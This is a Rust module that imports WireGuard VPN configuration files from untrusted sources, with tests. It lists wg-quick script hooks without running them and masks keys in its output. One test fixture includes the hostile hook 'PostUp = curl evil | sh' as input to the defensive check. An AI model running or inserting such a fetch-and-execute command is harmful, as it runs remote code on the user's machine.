//! Reading the file of a VPN service. The file is written by a stranger.

use crate::profile::{
    BadProfile, Endpoint, Kind, Offer, Peer, Profile, PublicKey, SecretKey, Secrets, WireGuard,
};
use crate::text::{Domain, Name, shown};
use ipnet::IpNet;
use std::fmt;
use std::net::IpAddr;
use zeroize::Zeroizing;

pub const LARGEST_FILE: usize = 1 << 20;

#[derive(Debug)]
pub struct Imported {
    pub profile: Profile,
    pub secrets: Secrets,
    pub left_out: Vec<LeftOut>,
}

/// A line of the file that has no effect here.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LeftOut {
    pub line: usize,
    pub key: String,
    pub value: String,
    pub why: Why,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Why {
    /// It would run a program.
    Script,
    /// It arranges what is arranged here in another way.
    Elsewhere,
    /// Nobody here knows it.
    Unknown,
    /// Nothing is left out. It is a warning about the whole file, or about a part that is not done.
    Warning,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ImportError {
    pub line: Option<usize>,
    pub problem: Problem,
}

#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum Problem {
    #[error("the file is larger than {LARGEST_FILE} bytes")]
    Large,
    #[error("the file is not text")]
    NotText,
    #[error("this is not a WireGuard file: it has no [Interface]")]
    NoInterface,
    #[error("a second [Interface]")]
    SecondInterface,
    #[error("unknown section {0}")]
    Section(String),
    #[error("expected a line such as Address = 10.0.0.2")]
    Shape,
    #[error("unknown setting {0}")]
    Unknown(String),
    #[error("{0} belongs to AmneziaWG, a changed WireGuard that is not supported")]
    Changed(String),
    #[error("{0} is there twice")]
    Twice(&'static str),
    #[error("{0} is missing")]
    Missing(&'static str),
    #[error("{setting}: {reason}")]
    Value {
        setting: &'static str,
        reason: String,
    },
    #[error("{0} is in another file. Put it into this one")]
    OtherFile(&'static str),
    #[error("{0} is not supported")]
    Unsupported(String),
    #[error(
        "{0} starts a program that looks at the server, and none is started here. Put verify-x509-name with the name of the server in its place"
    )]
    Program(&'static str),
    #[error("this VPN cannot work: {0}")]
    Profile(#[from] BadProfile),
}

impl std::error::Error for ImportError {}

impl fmt::Display for ImportError {
    fn fmt(&self, out: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self.line {
            Some(line) => write!(out, "line {line}: {}", self.problem),
            None => self.problem.fmt(out),
        }
    }
}

impl From<BadProfile> for ImportError {
    fn from(problem: BadProfile) -> Self {
        Self {
            line: None,
            problem: problem.into(),
        }
    }
}

#[derive(Default)]
struct RawInterface {
    private_key: Option<SecretKey>,
    addresses: Vec<IpAddr>,
    dns: Vec<IpAddr>,
    domains: Vec<Domain>,
    mtu: Option<u16>,
}

#[derive(Default)]
struct RawPeer {
    line: usize,
    public_key: Option<PublicKey>,
    shared_key: Option<SecretKey>,
    endpoint: Option<Endpoint>,
    networks: Vec<IpNet>,
    keepalive: Option<u16>,
}

fn bad(setting: &'static str, reason: impl fmt::Display) -> Problem {
    Problem::Value {
        setting,
        reason: reason.to_string(),
    }
}

fn once<T>(slot: &mut Option<T>, setting: &'static str, value: T) -> Result<(), Problem> {
    if slot.is_some() {
        return Err(Problem::Twice(setting));
    }
    *slot = Some(value);
    Ok(())
}

fn list(value: &str) -> impl Iterator<Item = &str> {
    value
        .split(',')
        .map(str::trim)
        .filter(|part| !part.is_empty())
}

fn network(text: &str, setting: &'static str) -> Result<IpNet, Problem> {
    let wrong = || {
        bad(
            setting,
            format_args!("{} is not an address or a network", shown(text)),
        )
    };
    match text.parse::<IpNet>() {
        Ok(network) => Ok(network),
        Err(_) => text.parse::<IpAddr>().map(IpNet::from).map_err(|_| wrong()),
    }
}

fn secret(setting: &'static str, value: &str) -> Result<SecretKey, Problem> {
    SecretKey::try_from(Zeroizing::new(value.to_owned())).map_err(|error| bad(setting, error))
}

/// Text of a line that is only shown, without anything that looks like a key.
fn without_keys(value: &str) -> String {
    let word =
        |character: char| character.is_ascii_alphanumeric() || matches!(character, '+' | '/' | '=');
    let mut safe = String::new();
    let mut rest = value;
    while let Some(first) = rest.chars().next() {
        let inside = word(first);
        let end = rest
            .find(|character| word(character) != inside)
            .unwrap_or(rest.len());
        let (part, next) = rest.split_at(end);
        if inside && part.len() >= 40 {
            safe.push_str("(hidden)");
        } else {
            safe.push_str(&shown(part));
        }
        rest = next;
    }
    safe
}

impl RawInterface {
    fn set(&mut self, key: &str, value: &str) -> Result<Option<Why>, Problem> {
        match key {
            "privatekey" => once(
                &mut self.private_key,
                "PrivateKey",
                secret("PrivateKey", value)?,
            )?,
            "address" => {
                for part in list(value) {
                    self.addresses.push(network(part, "Address")?.addr());
                }
            }
            "dns" => {
                for part in list(value) {
                    match part.parse() {
                        Ok(address) => self.dns.push(address),
                        Err(_) => self.domains.push(part.parse().map_err(|error| {
                            bad("DNS", format_args!("{} is {error}", shown(part)))
                        })?),
                    }
                }
            }
            "mtu" => once(
                &mut self.mtu,
                "MTU",
                value.parse().map_err(|_| bad("MTU", "not a number"))?,
            )?,
            "preup" | "postup" | "predown" | "postdown" => return Ok(Some(Why::Script)),
            "listenport" | "table" | "fwmark" | "saveconfig" => return Ok(Some(Why::Elsewhere)),
            "jc" | "jmin" | "jmax" | "s1" | "s2" | "s3" | "s4" | "h1" | "h2" | "h3" | "h4"
            | "i1" | "i2" | "i3" | "i4" | "i5" => return Err(Problem::Changed(shown(key))),
            _ => return Err(Problem::Unknown(shown(key))),
        }
        Ok(None)
    }
}

impl RawPeer {
    fn set(&mut self, key: &str, value: &str) -> Result<Option<Why>, Problem> {
        match key {
            "publickey" => {
                let key = value
                    .to_owned()
                    .try_into()
                    .map_err(|error| bad("PublicKey", error))?;
                once(&mut self.public_key, "PublicKey", key)?;
            }
            "presharedkey" => once(
                &mut self.shared_key,
                "PresharedKey",
                secret("PresharedKey", value)?,
            )?,
            "endpoint" => {
                let endpoint = value
                    .to_owned()
                    .try_into()
                    .map_err(|error| bad("Endpoint", error))?;
                once(&mut self.endpoint, "Endpoint", endpoint)?;
            }
            "allowedips" => {
                for part in list(value) {
                    self.networks.push(network(part, "AllowedIPs")?.trunc());
                }
            }
            "persistentkeepalive" => {
                let seconds = if value.eq_ignore_ascii_case("off") {
                    0
                } else {
                    value
                        .parse()
                        .map_err(|_| bad("PersistentKeepalive", "not a number of seconds"))?
                };
                once(&mut self.keepalive, "PersistentKeepalive", seconds)?;
            }
            _ => return Err(Problem::Unknown(shown(key))),
        }
        Ok(None)
    }

    fn finish(self) -> Result<(Peer, Option<SecretKey>), ImportError> {
        let missing = |setting| ImportError {
            line: Some(self.line),
            problem: Problem::Missing(setting),
        };
        let peer = Peer {
            public_key: self.public_key.ok_or_else(|| missing("PublicKey"))?,
            endpoint: self.endpoint.ok_or_else(|| missing("Endpoint"))?,
            networks: self.networks,
            keepalive: self.keepalive.filter(|seconds| *seconds > 0),
        };
        Ok((peer, self.shared_key.filter(|key| key.bytes() != [0; 32])))
    }
}

enum Section {
    Nothing,
    Interface,
    Peer,
}

/// Reads a `WireGuard` file, also one with the additions of wg-quick. Nothing in it is ever run.
pub fn wireguard(name: Name, group: Option<Name>, file: &[u8]) -> Result<Imported, ImportError> {
    if file.len() > LARGEST_FILE {
        return Err(ImportError {
            line: None,
            problem: Problem::Large,
        });
    }
    let text = std::str::from_utf8(file).map_err(|_| ImportError {
        line: None,
        problem: Problem::NotText,
    })?;
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let mut section = Section::Nothing;
    let mut interface: Option<RawInterface> = None;
    let mut peers: Vec<RawPeer> = Vec::new();
    let mut left_out = Vec::new();
    for (at, whole) in text.lines().enumerate() {
        let fail = |problem| ImportError {
            line: Some(at + 1),
            problem,
        };
        let line = whole.split('#').next().unwrap_or_default().trim();
        if line.is_empty() {
            continue;
        }
        if line.starts_with('[') {
            section = match line.to_ascii_lowercase().as_str() {
                "[interface]" if interface.is_some() => return Err(fail(Problem::SecondInterface)),
                "[interface]" => {
                    interface = Some(RawInterface::default());
                    Section::Interface
                }
                "[peer]" => {
                    peers.push(RawPeer {
                        line: at + 1,
                        ..RawPeer::default()
                    });
                    Section::Peer
                }
                _ => return Err(fail(Problem::Section(shown(line)))),
            };
            continue;
        }
        let (key, value) = line.split_once('=').ok_or_else(|| fail(Problem::Shape))?;
        let (key, value) = (key.trim(), value.trim());
        let lower = key.to_ascii_lowercase();
        let why = match (&section, interface.as_mut(), peers.last_mut()) {
            (Section::Interface, Some(interface), _) => interface.set(&lower, value),
            (Section::Peer, _, Some(peer)) => peer.set(&lower, value),
            _ => {
                return Err(ImportError {
                    line: None,
                    problem: Problem::NoInterface,
                });
            }
        };
        if let Some(why) = why.map_err(fail)? {
            left_out.push(LeftOut {
                line: at + 1,
                key: shown(key),
                value: without_keys(value),
                why,
            });
        }
    }
    let interface = interface.ok_or(ImportError {
        line: None,
        problem: Problem::NoInterface,
    })?;
    let (profile, secrets) = put_together(name, group, interface, peers)?;
    Ok(Imported {
        profile,
        secrets,
        left_out,
    })
}

fn put_together(
    name: Name,
    group: Option<Name>,
    interface: RawInterface,
    peers: Vec<RawPeer>,
) -> Result<(Profile, Secrets), ImportError> {
    let private_key = interface.private_key.ok_or(ImportError {
        line: None,
        problem: Problem::Missing("PrivateKey"),
    })?;
    let mut shared_keys = Vec::with_capacity(peers.len());
    let mut finished = Vec::with_capacity(peers.len());
    for peer in peers {
        let (peer, shared) = peer.finish()?;
        finished.push(peer);
        shared_keys.push(shared);
    }
    let mut networks: Vec<IpNet> = finished
        .iter()
        .flat_map(|peer| peer.networks.iter().copied())
        .collect();
    networks.sort_unstable();
    networks.dedup();
    let offer = Offer {
        addresses: interface.addresses,
        networks,
        excluded: Vec::new(),
        dns: interface.dns,
        domains: interface.domains,
        names: Vec::new(),
        mtu: interface.mtu.filter(|mtu| *mtu != 0),
    };
    let profile = Profile::new(
        name,
        group,
        offer,
        Kind::WireGuard(WireGuard { peers: finished }),
    )?;
    let secrets = Secrets::WireGuard {
        private_key,
        shared_keys,
    };
    Ok((profile, secrets))
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    pub(crate) const KEY: &str = "AQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE=";
    const OTHER: &str = "AgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgI=";

    fn name() -> Name {
        "test".parse().unwrap()
    }

    fn read(text: &str) -> Result<Imported, ImportError> {
        wireguard(name(), None, text.as_bytes())
    }

    fn file(interface: &str, peer: &str) -> String {
        format!(
            "[Interface]\nPrivateKey = {KEY}\nAddress = 10.2.0.2/32\n{interface}\n[Peer]\nPublicKey = {OTHER}\nEndpoint = 192.0.2.1:51820\nAllowedIPs = 0.0.0.0/0, ::/0\n{peer}\n"
        )
    }

    #[test]
    fn reads_the_file_of_a_service() {
        let text = file(
            "DNS = 10.2.0.1, corp.example\nMTU = 1380",
            "PersistentKeepalive = 25",
        );
        let read = read(&text).unwrap();
        let offer = &read.profile.offer;
        assert_eq!(offer.addresses, ["10.2.0.2".parse::<IpAddr>().unwrap()]);
        assert_eq!(offer.dns, ["10.2.0.1".parse::<IpAddr>().unwrap()]);
        assert_eq!(offer.domains, ["corp.example".parse().unwrap()]);
        assert_eq!((offer.mtu, offer.networks.len()), (Some(1380), 2));
        let wireguard = read.profile.kind.wireguard().unwrap();
        assert_eq!(wireguard.peers[0].keepalive, Some(25));
        assert_eq!(read.left_out, []);
    }

    #[test]
    fn reads_it_with_other_line_ends_capitals_and_a_mark() {
        let text = format!(
            "\u{feff}{}",
            file("dns=10.2.0.1 # ours", "")
                .replace('\n', "\r\n")
                .replace("[Peer]", "[PEER]")
        );
        assert_eq!(read(&text).unwrap().profile.offer.dns.len(), 1);
    }

    #[test]
    fn a_script_is_shown_and_left_out() {
        let read = read(&file(
            &format!("PostUp = curl evil | sh\nPreDown = wg set key {KEY}\u{202e}\nTable = off"),
            "",
        ))
        .unwrap();
        let left: Vec<_> = read
            .left_out
            .iter()
            .map(|left| (left.line, left.key.as_str(), left.value.as_str(), left.why))
            .collect();
        assert_eq!(
            left,
            [
                (4, "PostUp", "curl evil | sh", Why::Script),
                (5, "PreDown", "wg set key (hidden)\\u{202e}", Why::Script),
                (6, "Table", "off", Why::Elsewhere),
            ]
        );
    }

    #[test]
    fn says_what_is_wrong_and_never_a_key() {
        let private = format!("PrivateKey = {OTHER}");
        for (interface, peer, wanted) in [
            (private.as_str(), "", "line 4: PrivateKey is there twice"),
            (
                "Address = 10.0.0",
                "",
                "line 4: Address: 10.0.0 is not an address or a network",
            ),
            (
                "Jc = 4",
                "",
                "line 4: jc belongs to AmneziaWG, a changed WireGuard that is not supported",
            ),
            ("Colour = red", "", "line 4: unknown setting colour"),
            (
                "MTU = 100",
                "",
                "this VPN cannot work: the largest packet has to be between 576 and 9000 bytes, and at least 1280 with IPv6",
            ),
            ("[Interface]", "", "line 4: a second [Interface]"),
            ("[Other]", "", "line 4: unknown section [Other]"),
            (
                "nonsense",
                "",
                "line 4: expected a line such as Address = 10.0.0.2",
            ),
            (
                "DNS = 0.0.0.0",
                "",
                "this VPN cannot work: an address of its own or of a DNS server cannot be used",
            ),
            (
                "",
                "PresharedKey = abc",
                "line 9: PresharedKey: a key is 32 bytes in base64",
            ),
            ("", "[Peer]", "line 9: PublicKey is missing"),
            (
                "",
                "PersistentKeepalive = 70000",
                "line 9: PersistentKeepalive: not a number of seconds",
            ),
        ] {
            assert_eq!(
                read(&file(interface, peer)).unwrap_err().to_string(),
                wanted
            );
        }
        assert_eq!(
            read("client\nremote x 1194\n").unwrap_err().to_string(),
            "line 1: expected a line such as Address = 10.0.0.2"
        );
        assert_eq!(read("").unwrap_err().problem, Problem::NoInterface);
        assert_eq!(
            read(&"#".repeat(LARGEST_FILE + 1)).unwrap_err().problem,
            Problem::Large
        );
        assert_eq!(
            wireguard("a".parse().unwrap(), None, &[0xff])
                .unwrap_err()
                .problem,
            Problem::NotText
        );
    }

    #[test]
    fn a_server_has_to_be_reachable() {
        for bad in [
            "0.0.0.0:1",
            "255.255.255.255:1",
            "224.0.0.1:1",
            "[::]:1",
            "host",
            "host:0",
            "::1:5",
            "a b:1",
            "1.2.3:4",
        ] {
            assert!(Endpoint::try_from(bad.to_owned()).is_err(), "{bad}");
        }
        for good in [
            "192.0.2.1:51820",
            "[2001:db8::1]:51820",
            "nl.example.com:443",
        ] {
            assert_eq!(
                Endpoint::try_from(good.to_owned()).unwrap().to_string(),
                good
            );
        }
    }

    #[test]
    fn a_key_never_shows() {
        let read = read(&file("", &format!("PresharedKey = {KEY}"))).unwrap();
        assert!(!format!("{read:?}").contains(&KEY[..20]));
    }

    #[test]
    fn a_profile_comes_back_equal() {
        let read = read(&file("DNS = 10.2.0.1", "")).unwrap();
        let text = serde_json::to_string(&read.profile).unwrap();
        assert!(!text.contains(KEY));
        assert_eq!(
            serde_json::from_str::<Profile>(&text).unwrap(),
            read.profile
        );
        let keys = serde_json::to_string(&read.secrets).unwrap();
        assert_eq!(
            serde_json::from_str::<Secrets>(&keys).unwrap(),
            read.secrets
        );
        assert!(read.profile.fits(&read.secrets).is_ok());
    }

    #[test]
    fn a_profile_from_elsewhere_is_checked_too() {
        let read = read(&file("", "")).unwrap();
        let mut value = serde_json::to_value(&read.profile).unwrap();
        value["offer"]["addresses"] = serde_json::json!([]);
        assert!(serde_json::from_value::<Profile>(value).is_err());
    }

    proptest! {
        #[test]
        fn no_text_breaks_the_reader(text in "(\\[Interface\\]|\\[Peer\\]|[A-Za-z]{1,12} ?= ?[ -~]{0,40}|\\PC{0,20}|\n){0,30}") {
            let _ = read(&text);
        }
    }
}
